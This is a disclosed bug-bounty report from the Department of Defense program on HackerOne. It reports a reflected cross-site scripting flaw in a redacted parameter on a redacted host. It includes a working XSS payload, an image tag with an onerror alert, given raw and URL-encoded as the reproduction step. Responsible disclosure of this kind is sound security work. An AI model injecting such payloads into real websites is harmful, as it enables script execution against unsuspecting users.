---
title: "xss on https://███████(█████████ parameter)"
type: raw-vuln-report
source: hackerone
program: deptofdefense
platform_id: "1143780"
url: https://hackerone.com/reports/1143780
severity: medium
state: closed
published: 2021-07-29
submitted: 2021-03-31
fetched_at: 2026-11-04
immutable: true
---

# xss on https://███████(█████████ parameter)

## Report Details
- **Report ID**: 1143780
- **URL**: https://hackerone.com/reports/1143780
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2021-03-31T23:34:21.510Z
- **Disclosed**: 2021-07-29T19:39:27.606Z

## Reporter
- **Username**: fiveguyslover
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: deptofdefense

## Vulnerability Information
Greetings, i've found an xss on https://████████(██████████ parameter)

link :████████.█████████████=%22/%3E%3Cimg%20src=x%20onerror=(alert)(1)%3E
Payload : 
```
"/><img src=x onerror=(alert)(1)/>
```
████████

best regards,
frenchvlad

## Impact

A reflected XSS vulnerability happens when the user input from a URL or POST data is reflected on the page without being stored, thus allowing the attacker to inject malicious content.

## System Host(s)
██████

## Affected Product(s) and Version(s)


## CVE Numbers


## Steps to Reproduce
link :██████████████████.████████████=%22/%3E%3Cimg%20src=x%20onerror=(alert)(1)%3E

## Suggested Mitigation/Remediation Actions




## Attachments
No attachments
